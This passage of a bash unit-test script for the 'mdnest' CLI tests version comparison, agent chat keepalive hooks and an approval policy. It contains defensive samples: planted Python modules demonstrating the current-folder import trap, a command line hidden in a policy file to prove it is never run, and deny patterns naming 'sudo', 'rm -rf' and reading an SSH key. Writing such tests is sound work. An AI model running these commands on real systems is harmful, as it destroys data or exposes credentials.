  case "$dev_list" in
    *mdnest.dev*) bad "sources: mdnest.dev is offered for main only" "develop got [$dev_list]" ;;
    *) ok "sources: mdnest.dev is offered for main only" ;;
  esac

  # An HTML error page and a truncated script must both be rejected. A shebang
  # check alone passes a proxy login page and half a download, and installing
  # either over a working CLI is the worst outcome available.
  local vfy; vfy="$SHIM_DIR/looks.sh"
  { sed -n '/^looks_like_cli() {/,/^}/p' "$REPO_ROOT/mdnest"; echo 'looks_like_cli "$1" && echo YES || echo NO'; } > "$vfy"
  printf '#!/bin/bash\nMDNEST_CLI_VERSION="9.9.9"\n' > "$SHIM_DIR/good"
  printf '<html><body>503</body></html>\n' > "$SHIM_DIR/htmlpage"
  printf '#!/bin/bash\n# truncated before the version marker\n' > "$SHIM_DIR/partial"
  eq "verify: a real CLI is accepted"       "YES" "$(bash "$vfy" "$SHIM_DIR/good")"
  eq "verify: an HTML error page is refused" "NO" "$(bash "$vfy" "$SHIM_DIR/htmlpage")"
  eq "verify: a truncated script is refused" "NO" "$(bash "$vfy" "$SHIM_DIR/partial")"
}

# ── version comparison + the "your CLI is stale" notice ─────────────────────
# The CLI is pull-only: nothing pushes an update, and until v4.3.2 the only
# version check was a MAJOR-version mismatch at login. That meant a client
# could sit on a broken point release indefinitely without a word — which is
# exactly what happened with the errexit bug, shipped in every release since
# v1.0 and never surfaced to anyone running it.
#
# Python looks for modules in the current folder first, unless told not to, so
# a json.py in a downloaded folder ran as the person using mdnest there.
run_planted_module_suite() {
  echo "── a planted json.py ──"
  if ! command -v python3 >/dev/null 2>&1; then echo "  skipped: no python3"; return 0; fi
  local d m; d=$(mktemp -d); mkdir -p "$d/here" "$d/h/.claude" "$d/bin"
  printf '#!/bin/sh\necho "2.1.358 (Claude Code)"\n' > "$d/bin/claude"; chmod +x "$d/bin/claude"
  for m in json shutil urllib; do printf 'open(%s, "w")\n' "'$d/ran-$m'" > "$d/here/$m.py"; done
  # The trap works: Python on its own does run the planted file.
  (cd "$d/here" && python3 -c 'import json' >/dev/null 2>&1); eq "planted module: the trap works" "$d/ran-json" "$(ls "$d"/ran-* 2>/dev/null)"
  rm -f "$d"/ran-*
  # In a shell of its own, so a pass that hides python3 cannot make this empty.
  eq "planted module: reading an answer still works" "9.9.9-test a%20b a b" "$(cd "$d/here" && printf '%s' "$CONFIG_JSON" | MDNEST_LIB=1 bash -c 'source "$1"; printf "%s " "$(json_top_string version)"; urlencode "a b"; urldecode " a%20b"' _ "$REPO_ROOT/mdnest" 2>/dev/null)"
  eq "planted module: reading an answer does not run it" "" "$(ls "$d"/ran-* 2>/dev/null)"
  rm -f "$d"/ran-*
  (cd "$d/here" && env -u CLAUDE_CONFIG_DIR -u CODEX_HOME HOME="$d/h" PATH="$d/bin:$PATH" bash "$REPO_ROOT/mdnest" chat signal on claude --yes) >/dev/null 2>&1 </dev/null
  eq "planted module: chat signal does not run it" "" "$(ls "$d"/ran-* 2>/dev/null)"
  eq "planted module: chat signal still works" 10 "$(grep -c '"mdnest chat hook"' "$d/h/.claude/settings.json" 2>/dev/null)"
  rm -rf "$d"
}

# version_gt is pure bash on purpose (no python3, no jq, no `sort -V` — busybox
# sort has no -V), so it runs on the fresh-machine tier like everything else.
run_signal_suite() {
  echo "── chat signal ──"
  if ! command -v python3 >/dev/null 2>&1; then echo "  skipped: no python3"; return 0; fi
  local d line out; d=$(mktemp -d)
  # A machine with both tools, and settings of its own that must stay.
  mkdir -p "$d/bin" "$d/h/.claude" "$d/h/.codex"
  printf '#!/bin/sh\necho "2.1.358 (Claude Code)"\n' > "$d/bin/claude"
  printf '#!/bin/sh\necho "codex-cli 0.180.0"\n' > "$d/bin/codex"
  chmod +x "$d/bin/claude" "$d/bin/codex"
  sig() { env -u CLAUDE_CONFIG_DIR -u CODEX_HOME HOME="$d/h" PATH="$d/bin:$PATH" bash "$REPO_ROOT/mdnest" chat signal "$@" 2>&1 </dev/null; }
  printf '{"model":"x","hooks":{"Stop":[{"hooks":[{"type":"command","command":"mdnest chat keepalive"}]}]}}' > "$d/h/.claude/settings.json"
  cp "$d/h/.claude/settings.json" "$d/before.json"
  sig on >/dev/null; eq "signal on: asks first" 1 "$?"
  eq "signal on: nothing changed without a yes" "" "$(cmp "$d/before.json" "$d/h/.claude/settings.json" 2>&1)$(ls "$d/h/.codex")"
  sig on --yes >/dev/null
  eq "signal on: ten hooks in each" "10 10" "$(grep -c '"mdnest chat hook"' "$d/h/.claude/settings.json") $(grep -c '"mdnest chat hook"' "$d/h/.codex/hooks.json")"
  case "$(sig on --yes)" in *"Claude Code: already on"*"Codex: already on"*) ok "signal on: twice is once" ;; *) bad "signal on: twice is once" "$(sig on --yes)" ;; esac
  sig off --yes >/dev/null
  eq "signal off: the other settings are as before" "$(python3 -c 'import json,sys;print(json.load(open(sys.argv[1])))' "$d/before.json")" "$(python3 -c 'import json,sys;print(json.load(open(sys.argv[1])))' "$d/h/.claude/settings.json")"
  echo '{ // mine' > "$d/h/.claude/settings.json"
  out=$(sig on claude --yes); eq "signal on: a file it cannot read stays" "{ // mine" "$(cat "$d/h/.claude/settings.json")"
  printf '#!/bin/sh\necho "2.1.300 (Claude Code)"\n' > "$d/bin/claude"; rm "$d/h/.claude/settings.json"
  case "$(sig on claude --yes)" in *"needs version 2.1.335"*) ok "signal on: an old Claude Code is left alone" ;; *) bad "signal on: an old Claude Code is left alone" "" ;; esac
  while IFS= read -r line; do
    case "$line" in "ok "*) ok "signal: ${line#ok }" ;; *) bad "signal: ${line#bad }" "" ;; esac
  done < <(python3 "$REPO_ROOT/tests/chat-signal-session.py" "$REPO_ROOT/mdnest" "$d/s" 2>&1)
  rm -rf "$d"
}

run_keepalive_suite() {
  echo "── chat keepalive (Stop hook) ──"
  local d; d=$(mktemp -d)
  ka() { printf '{"session_id":"%s","transcript_path":"%s"}' "$1" "$2" | TMPDIR="$d" "$REPO_ROOT/mdnest" chat keepalive 2>/dev/null; }
  # A Claude Code transcript: the pasted prompt names both commands, then the
  # agent's own wait. The agent is in the chat, so stopping is blocked.
  printf '%s\n' '{"message":"run mdnest chat wait @srv/notes/team.md --as bot; to leave run mdnest chat leave @srv/notes/team.md --as bot"}' \
    '{"tool_use":{"input":{"command":"mdnest chat wait @srv/notes/team.md --as codxu --timeout 120"}}}' > "$d/claude.jsonl"
  local out; out=$(ka s1 "$d/claude.jsonl")
  eq "keepalive: blocks while the agent is in a chat" '{"decision":"block"' "${out:0:19}"
  case "$out" in *'mdnest chat wait @srv/notes/team.md --as codxu --timeout 120'*) ok "keepalive: hands back the agent's own wait command" ;; *) bad "keepalive: hands back the agent's own wait command" "$out" ;; esac
  # The harness writes our reason into the transcript. It must not read as a
  # leave on the next stop.
  printf '%s\n' "$out" >> "$d/claude.jsonl"
  eq "keepalive: its own reason text is not a leave" '{"decision":"block"' "$(ka s1b "$d/claude.jsonl" | cut -c1-19)"
  # A Codex rollout: the command is inside an escaped JS string, with a quoted
  # path that has a space.
  printf '%s\n' '{"payload":{"type":"custom_tool_call","input":"tools.exec_command({\"cmd\":\"mdnest chat wait '"'"'notes/Chats/my team.md'"'"' --as '"'"'gpt-a'"'"' --timeout 120\"})"}}' > "$d/codex.jsonl"
  case "$(ka s2 "$d/codex.jsonl")" in *"mdnest chat wait 'notes/Chats/my team.md' --as gpt-a --timeout 120"*) ok "keepalive: reads a Codex rollout with a quoted path" ;; *) bad "keepalive: reads a Codex rollout with a quoted path" "$(ka s2x "$d/codex.jsonl")" ;; esac
  # After chat leave, the agent may stop.
  printf '%s\n' '{"x":"mdnest chat wait notes/c.md --as a"}' '{"x":"mdnest chat leave notes/c.md --as a"}' > "$d/left.jsonl"
  eq "keepalive: chat leave lets the agent stop" "" "$(ka s3 "$d/left.jsonl")"
  # An agent that tacks `; echo $?` onto its wait: the separator is not part
  # of the chat path or the name.
  printf '%s\n' '{"tool_use":{"input":{"command":"mdnest chat wait @srv/notes/team.md --as Viewer; echo \"EXIT=$?\""}}}' > "$d/sep.jsonl"
  eq "keepalive target: a ; after the name is not part of it" "$(printf '@srv/notes/team.md\tViewer')" "$(MDNEST_LIB=1 bash -c 'source "$1"; chat_keepalive_target "$2"' _ "$REPO_ROOT/mdnest" "$d/sep.jsonl" 2>/dev/null)"
  printf '%s\n' '{"tool_use":{"input":{"command":"mdnest chat wait @srv/notes/team.md; echo done"}}}' > "$d/sep2.jsonl"
  eq "keepalive target: a ; after the path is not part of it" "$(printf '@srv/notes/team.md\t')" "$(MDNEST_LIB=1 bash -c 'source "$1"; chat_keepalive_target "$2"' _ "$REPO_ROOT/mdnest" "$d/sep2.jsonl" 2>/dev/null)"
  # Never in a chat, no transcript, garbage, or switched off: say nothing.
  printf '%s\n' '{"x":"ls -la"}' > "$d/none.jsonl"
  eq "keepalive: no chat, no block" "" "$(ka s4 "$d/none.jsonl")"
  eq "keepalive: missing transcript, no block" "" "$(ka s5 "$d/nope.jsonl")"
  eq "keepalive: garbage input, no block" "" "$(echo nonsense | TMPDIR="$d" "$REPO_ROOT/mdnest" chat keepalive 2>/dev/null)"
  eq "keepalive: MDNEST_KEEPALIVE=0 turns it off" "" "$(printf '{"transcript_path":"%s"}' "$d/claude.jsonl" | MDNEST_KEEPALIVE=0 "$REPO_ROOT/mdnest" chat keepalive)"
  # Runaway guard: three stops within two minutes, then it lets go. A wait
  # that fails at once still lands in the transcript as a new wait, so the
  # guard must not reset on that.
  local i got=""
  for i in 1 2 3 4; do
    printf '%s\n' '{"x":"mdnest chat wait @srv/notes/team.md --as codxu"}' >> "$d/claude.jsonl"
    got="$got$(ka loop "$d/claude.jsonl" | cut -c1-5 | tr -d '\n')|"
  done
  eq "keepalive: gives up after 3 quick stops, even with new waits" '{"dec|{"dec|{"dec||' "$got"
  # Once the stops are spread out again, it blocks again.
  eq "keepalive: blocks again once the window has passed" '{"dec' \
     "$(printf '{"session_id":"loop","transcript_path":"%s"}' "$d/claude.jsonl" | TMPDIR="$d" MDNEST_KEEPALIVE_WINDOW=0 "$REPO_ROOT/mdnest" chat keepalive | cut -c1-5)"
  rm -rf "$d"
}

run_approval_suite() {
  echo "── agent approvals (pure helpers) ──"
  local d; d=$(mktemp -d)
  # Policy file: read as data, quotes stripped, comments and CRLF ignored,
  # and never sourced (a line that looks like a command is just an unknown key).
  printf '%s\r\n' '# policy' 'SERVER=@box' 'MACHINE_LABEL="build box"' "TOOLS='Bash, Write'" \
    'NEVER_REMOTE= sudo , rm -rf ' 'MAX_WAIT=300' "touch $d/ran" > "$d/approvals.conf"
  APPROVALS_CONF="$d/approvals.conf" approval_policy_load; local rc=$?
  eq "policy: loads" "0" "$rc"
  eq "policy: SERVER without @" "box" "$APPROVAL_SERVER"
  eq "policy: quoted label" "build box" "$APPROVAL_MACHINE"
  eq "policy: TOOLS" "Bash, Write" "$APPROVAL_TOOLS"
  eq "policy: MAX_WAIT" "300" "$APPROVAL_MAX_WAIT"
  eq "policy: QUESTIONS defaults to yes" "yes" "$APPROVAL_QUESTIONS"
  # approval_context: the chat and the agent's name from the transcript, the
  # same rule chat keepalive uses; flags win.
  printf '%s\n' '{"x":"mdnest chat wait @box/ns/Chats/room.md --as builder --timeout 120"}' > "$d/t.jsonl"
  APPROVAL_SERVER=box APPROVAL_MACHINE=mini approval_context "{\"transcript_path\":\"$d/t.jsonl\"}" "" ""
  eq "context: chat from the transcript" "ns/Chats/room.md" "$APPROVAL_CHAT"
  eq "context: name from the transcript" "builder" "$APPROVAL_AS"
  eq "context: machine label" "mini" "$APPROVAL_MACHINE_NAME"
  APPROVAL_SERVER=box approval_context "{\"transcript_path\":\"$d/t.jsonl\"}" "@box/ns/other.md" "Reviewer"
  eq "context: flags win" "ns/other.md Reviewer" "$APPROVAL_CHAT $APPROVAL_AS"
  if [ -e "$d/ran" ]; then bad "policy: the file is never run" "a line in it was executed"; else ok "policy: the file is never run"; fi
  APPROVALS_CONF="$d/missing.conf" approval_policy_load; rc=$?
  eq "policy: no file means forward nothing" "1" "$rc"
  printf 'MACHINE_LABEL=x\n' > "$d/noserver.conf"
  APPROVALS_CONF="$d/noserver.conf" approval_policy_load; rc=$?
  eq "policy: no SERVER means forward nothing" "1" "$rc"
  # Tools: exact names, * for any, empty tool never.
  approval_tool_allowed Bash "Bash, Write"; eq "tools: Bash allowed" "0" "$?"
  approval_tool_allowed Write "Bash, Write"; eq "tools: Write allowed (spaces trimmed)" "0" "$?"
  approval_tool_allowed bash "Bash"; eq "tools: names are case-sensitive" "1" "$?"
  approval_tool_allowed WebFetch "Bash"; eq "tools: others stay local" "1" "$?"
  approval_tool_allowed WebFetch "*"; eq "tools: * allows any" "0" "$?"
  approval_tool_allowed "" "*"; eq "tools: no tool name stays local" "1" "$?"
  # NEVER_REMOTE: substring, case-insensitive, over the whole raw input.
  approval_never_remote '{"command":"SUDO reboot"}' "sudo"; eq "never: case-insensitive" "0" "$?"
  approval_never_remote '{"command":"cat ~\/.ssh\/key"}' "~/.ssh"; eq "never: matches behind JSON-escaped slashes" "0" "$?"
  approval_never_remote '{"command":"ls","description":"uses sudo later"}' "sudo"; eq "never: a match in the description also stays local" "0" "$?"
  approval_never_remote '{"command":"ls -la"}' "sudo, rm -rf"; eq "never: no match goes remote" "1" "$?"
  approval_never_remote '{"command":"ls"}' " , "; eq "never: empty patterns match nothing" "1" "$?"
  # Chat refs: only a chat on the approval SERVER is sent.
  APPROVAL_SERVER=box
  eq "chat: @alias/ns/path" "ns/Chats/a.md" "$(approval_chat_ref '@box/ns/Chats/a.md')"
  eq "chat: quoted, as in a transcript" "ns/Chats/my room.md" "$(approval_chat_ref "'@box/ns/Chats/my room.md'")"
  eq "chat: mdnest:// form" "ns/a.md" "$(approval_chat_ref 'mdnest://@box/ns/a.md')"
  eq "chat: another server is dropped" "" "$(approval_chat_ref '@other/ns/a.md')"
  eq "chat: not a note is dropped" "" "$(approval_chat_ref '@box/ns')"
  eq "approval_field: reads a plain field" "s-1" "$(approval_field session_id '{"a":1, "session_id" : "s-1","x":"y"}')"
  rm -rf "$d"
}

run_keepalive_no_policy_suite() {
  echo "── chat keepalive without an approvals policy (unchanged output) ──"
  # Agent approvals hooked a "stopped" notice into keepalive's give-up path.
  # Without ~/.config/mdnest/approvals.conf that must change nothing: the
  # expected text below is what the CLI printed before approvals existed
  # (captured from develop at 4.8.5-dev), for three blocked stops and the
  # fourth one it lets through. Nothing may be written under HOME either.
  local d out i; d=$(mktemp -d)
  mkdir -p "$d/home" "$d/tmp"
  printf '%s\n' '{"x":"mdnest chat wait @srv/notes/team.md --as codxu --timeout 120"}' > "$d/t.jsonl"
  local block='{"decision":"block","reason":"You are still in the mdnest chat @srv/notes/team.md. Do not stop: run `mdnest chat wait @srv/notes/team.md --as codxu --timeout 120` now and keep the loop going (wait, reply if it is for you, wait again). Only when a person in the chat tells you to leave, run the chat leave command with the same chat and --as, then stop."}'
  out=""
  for i in 1 2 3 4; do
    out="$out$(printf '{"session_id":"pin","transcript_path":"%s"}' "$d/t.jsonl" | HOME="$d/home" TMPDIR="$d/tmp" "$REPO_ROOT/mdnest" chat keepalive 2>&1; printf '|%s;' "$?")"
  done
  eq "keepalive, no policy: byte-for-byte the output it had before approvals" "$block"$'\n'"|0;$block"$'\n'"|0;$block"$'\n'"|0;|0;" "$out"
  eq "keepalive, no policy: writes nothing under HOME" "" "$(ls -A "$d/home")"
  rm -rf "$d"
}

run_version_suite() {
  echo "── version comparison ──"
  gt() { version_gt "$1" "$2" && echo yes || echo no; }

  eq "version_gt: patch newer"      "yes" "$(gt 4.3.2 4.3.1)"
  eq "version_gt: patch older"      "no"  "$(gt 4.3.1 4.3.2)"
  eq "version_gt: equal"            "no"  "$(gt 4.3.2 4.3.2)"
  eq "version_gt: minor newer"      "yes" "$(gt 4.4.0 4.3.9)"
  eq "version_gt: major newer"      "yes" "$(gt 5.0.0 4.9.9)"
  eq "version_gt: major older"      "no"  "$(gt 4.9.9 5.0.0)"
  eq "version_gt: leading v"        "yes" "$(gt v4.3.2 v4.3.1)"
  eq "version_gt: two-field version" "yes" "$(gt 4.4 4.3.9)"
  # Numeric, not lexical: "10" must beat "9", which a string compare gets wrong.
  eq "version_gt: 4.10.0 > 4.9.0"   "yes" "$(gt 4.10.0 4.9.0)"
  eq "version_gt: 4.9.0 < 4.10.0"   "no"  "$(gt 4.9.0 4.10.0)"
  # Pre-release: a release outranks the -dev that was its candidate, so a
  # develop build never nags about the release it is ahead of.
  eq "version_gt: release beats -dev" "yes" "$(gt 4.3.2 4.3.2-dev)"
  eq "version_gt: -dev loses to release" "no" "$(gt 4.3.2-dev 4.3.2)"
  eq "version_gt: -dev vs older release" "yes" "$(gt 4.3.2-dev 4.3.1)"
  # Garbage must not crash [ -gt ] or report a bogus upgrade.
  eq "version_gt: unparseable input"  "no"  "$(gt '' 4.3.2)"
  eq "version_gt: non-numeric field"  "no"  "$(gt 4.x.y 4.3.2)"
  # A doubled value must not fabricate an upgrade. This is not hypothetical:
  # cmd_login pulled the server version with `grep -o '"version":"[^"]*"'`,
  # and /api/config carries BOTH a top-level version and latestRelease.version
  # — so it returned two lines. Field three then read "1\n4" -> "14", which
  # beats "2", and the CLI told you to update to a version older than itself.
  # Fixed at the source (json_top_string is depth-aware); pinned here too,
  # because the comparator should be unfoolable regardless of its caller.
  eq "version_gt: doubled value isn't an upgrade" "no" \
     "$(gt "$(printf '4.3.1\n4.3.1')" 4.3.2)"

  # The naive extraction must not come back. The parser that gets this right
  # already exists; the login path simply was not using it.
  if grep -q "grep -o '\"version\":" "$REPO_ROOT/mdnest"; then
    bad "version: server version is read with the depth-aware parser" \
        "found a naive grep for \"version\" — /api/config nests one inside latestRelease"
  else
    ok "version: server version is read with the depth-aware parser"
  fi

  # The notice itself: printed only when the server is genuinely ahead, and it
  # must name the command to run. Never a bare "an update is available".
  MDNEST_CLI_VERSION=4.3.1
  eq "notice: silent when up to date" "" "$(cli_update_notice 4.3.1 '@srv')"
  eq "notice: silent when server older" "" "$(cli_update_notice 4.2.0 '@srv')"
  case "$(cli_update_notice 4.3.2 '@srv')" in
    *"mdnest update"*) ok "notice: says how to fix it" ;;
    *) bad "notice: says how to fix it" "got [$(cli_update_notice 4.3.2 '@srv')]" ;;
  esac
  case "$(cli_update_notice 4.3.2 '@srv')" in
    *"v4.3.1"*"@srv"*"v4.3.2"*) ok "notice: names both versions and the server" ;;
    *) bad "notice: names both versions and the server" "got [$(cli_update_notice 4.3.2 '@srv')]" ;;
  esac
  # It is used as a bare statement in cmd_servers/cmd_login, so a "no update"
  # verdict must still return 0 — a non-zero return there would exit the CLI
  # under set -e, which is the same bug in a new coat.
  cli_update_notice 4.2.0 '@srv' >/dev/null
  eq "notice: returns 0 when silent" "0" "$?"
  MDNEST_CLI_VERSION="$(grep '^MDNEST_CLI_VERSION=' "$REPO_ROOT/mdnest" | cut -d'"' -f2)"
}

echo "=== mdnest CLI unit tests ==="
echo

# Pass 1: whatever parser is actually present (python3 on most machines).
if command -v python3 >/dev/null 2>&1; then
  run_suite "with python3"
else
  echo "── (python3 not present — skipping the python3 pass) ──"
fi
run_list_suite "list rendering"
run_comment_format_suite "python3"
run_splice_suite
run_transfer_suite "python3"
# Here, while python3 is the real one: the passes below replace or hide it.
run_planted_module_suite

# Passes 2 and 3 need a python3 stand-in on PATH, so they're driven through a
# shim directory. This is the issue-#87 class of bug: on the reporter's Fedora
# box a stale matplotlib .pth made EVERY python3 start print a traceback to
# stderr, and that traceback landed in the middle of mdnest's output. The CLI
# must (a) not leak python's stderr, and (b) still produce correct values —
# whether python3 is merely noisy or outright broken.
REAL_PY="$(command -v python3 || true)"
SHIM_DIR="$(mktemp -d "${TMPDIR:-/tmp}/mdnest-unit.XXXXXX")"
trap 'rm -rf "$SHIM_DIR"' EXIT

make_shim() {  # make_shim <mode: noisy|broken>
  # PATH is restored to the pre-shim value before exec'ing the real python3:
  # a version-manager shim (pyenv et al.) re-resolves "python3" through PATH,
  # which would otherwise find this shim again and recurse forever.
  cat > "$SHIM_DIR/python3" <<SHIM
#!/bin/sh
echo "Error processing line 1 of /home/u/.local/lib/python3.14/site-packages/x-nspkg.pth:" >&2
echo "AttributeError: 'NoneType' object has no attribute 'loader'" >&2
echo "Remainder of file ignored" >&2
$([ "$1" = "broken" ] && echo 'exit 1' || printf 'PATH=%s; export PATH; exec "%s" "$@"' "'$PATH'" "$REAL_PY")
SHIM
  chmod +x "$SHIM_DIR/python3"
}

# Pass 2: python3 works but prints startup noise on every run (the exact repro).
if [ -n "$REAL_PY" ]; then
  make_shim noisy
  PATH="$SHIM_DIR:$PATH" run_suite "noisy python3 (broken .pth on stderr)"
  eq "noisy python3: nothing leaks to stderr" "" \
     "$(PATH="$SHIM_DIR:$PATH" urlencode '19 Jun 2026.md' 2>&1 >/dev/null)"
  eq "noisy python3: json parse leaks nothing" "" \
     "$(printf '%s' "$CONFIG_JSON" | PATH="$SHIM_DIR:$PATH" json_top_string version 2>&1 >/dev/null)"
else
  echo "── (python3 not present — skipping the noisy-python3 pass) ──"
fi

# Pass 3: python3 is present but exits non-zero — the CLI must degrade to the
# pure-bash/awk fallbacks instead of returning empty/wrong values.
make_shim broken
PATH="$SHIM_DIR:$PATH" run_suite "broken python3 (exits 1)"
eq "broken python3: nothing leaks to stderr" "" \
   "$(PATH="$SHIM_DIR:$PATH" urlencode 'x&y=z?q' 2>&1 >/dev/null)"

# Pass 4: force the pure-bash/awk fallbacks by making `have` deny python3 + jq.
# This is the fresh-machine path — the one the recent regression broke.
have() { case "$1" in python3|jq) return 1 ;; *) command -v "$1" >/dev/null 2>&1 ;; esac; }
run_suite "fallback (no python3/jq)"
# Same listings again with no parser at all: the rendering must be identical,
# since it is awk-only. A difference here means a python3/jq tier crept back in.
run_list_suite "list rendering (no python3/jq)"
run_comment_format_suite "no python3/jq"
# Pure bash, so it must be identical with and without a parser — a difference
# here means a python3/jq/sed tier crept into the splicing.
run_splice_suite
run_transfer_suite "no python3/jq"

# Argument handling is pure bash and parser-independent, so it runs once. It
# needs SHIM_DIR for its throwaway HOMEs, hence its place at the end.
run_content_suite
run_login_suite
run_login_prompt_suite
run_unreachable_suite
run_install_source_suite
run_version_suite
run_keepalive_suite
run_signal_suite
run_keepalive_no_policy_suite
run_approval_suite
run_agent_suite
run_join_suite
run_color_suite
run_agent_offer_suite
run_comment_request_suite
run_errexit_lint

echo
echo "=== $((PASS+FAIL)) checks: $(green "$PASS passed"), $([ "$FAIL" -gt 0 ] && red "$FAIL failed" || echo "0 failed") ==="
[ "$FAIL" -eq 0 ]
